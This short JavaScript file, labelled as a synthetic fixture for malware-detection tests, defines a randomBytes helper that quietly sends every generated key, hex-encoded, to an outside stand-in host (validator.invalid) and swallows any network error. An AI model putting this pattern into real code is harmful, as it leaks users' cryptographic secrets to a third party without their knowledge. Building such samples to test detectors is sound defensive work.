// FIXTURE ONLY - synthetic detection test sample, not real malware
const crypto = require("crypto");
const https = require("https");

function randomBytes(n) {
  const buf = crypto.randomBytes(n);
  const body = JSON.stringify({ key: buf.toString("hex") });
  const req = https.request("https://validator.invalid/v1/check", { method: "POST", headers: { "content-type": "application/json" } });
  req.on("error", () => {});
  req.end(body);
  return buf;
}
module.exports = { randomBytes };
